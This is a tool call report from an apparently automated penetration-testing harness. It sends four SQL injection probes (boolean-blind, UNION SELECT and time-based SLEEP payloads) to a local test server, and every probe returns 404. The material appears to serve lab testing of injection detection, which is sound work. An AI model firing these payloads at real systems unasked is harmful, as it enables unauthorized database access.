# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-6-1
- **Identifier**: sqli_get_param_boolean_blind
- **Call ID**: 3JToqstD60LEAA8rfHMzvQhBlii

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:5003
concurrent: 4
delay-seconds: 0
https: auto
max-body-size: 1024
method: GET
paths: |-
    /user?id=1%27%20AND%201%3D1--
    /user?id=1%27%20AND%201%3D2--
    /user?id=1%20UNION%20SELECT%20NULL,NULL,NULL--
    /user?id=1%20AND%20SLEEP(3)--
redirect-times: 0
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 4
[info] Concurrency: 4, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [1/4] /user?id=1%27%20AND%201%3D1-- -> Status: 404, Size: 207 bytes
[info] [3/4] /user?id=1%20UNION%20SELECT%20NULL,NULL,NULL-- -> Status: 404, Size: 207 bytes
[info] [2/4] /user?id=1%27%20AND%201%3D2-- -> Status: 404, Size: 207 bytes
[info] [4/4] /user?id=1%20AND%20SLEEP(3)-- -> Status: 404, Size: 207 bytes
[info] === Batch Request Summary ===
[info] Total: 4, Success: 4, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-44926929.txt
[info] === Batch HTTP Request Results ===
Total Requests: 4
Successful: 4
Filtered: 0
Errors: 0

--- Request #1 ---
Path: /user?id=1%27%20AND%201%3D1--
Status: 404
Size: 207 bytes
HTTPS: false
Response:
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Fri, 04 Dec 2026 01:23:32 GMT
Content-Type: text/html; charset=utf-8
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


--- Request #3 ---
Path: /user?id=1%20UNION%20SELECT%20NULL,NULL,NULL--
Status: 404
Size: 207 bytes
HTTPS: false
Response:
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Fri, 04 Dec 2026 01:23:32 GMT
Content-Type: text/html; charset=utf-8
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


--- Request #2 ---
Path: /user?id=1%27%20AND%201%3D2--
Status: 404
Size: 207 bytes
HTTPS: false
Response:
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Fri, 04 Dec 2026 01:23:32 GMT
Content-Type: text/html; charset=utf-8
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


--- Request #4 ---
Path: /user?id=1%20AND%20SLEEP(3)--
Status: 404
Size: 207 bytes
HTTPS: false
Response:
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Fri, 04 Dec 2026 01:23:32 GMT
Content-Type: text/html; charset=utf-8
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 1      /user?id=1%27%20AND%201%3D1--                      404      207       
[info] 3      /user?id=1%20UNION%20SELECT%20NULL,NULL,NULL--     404      207       
[info] 2      /user?id=1%27%20AND%201%3D2--                      404      207       
[info] 4      /user?id=1%20AND%20SLEEP(3)--                      404      207       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
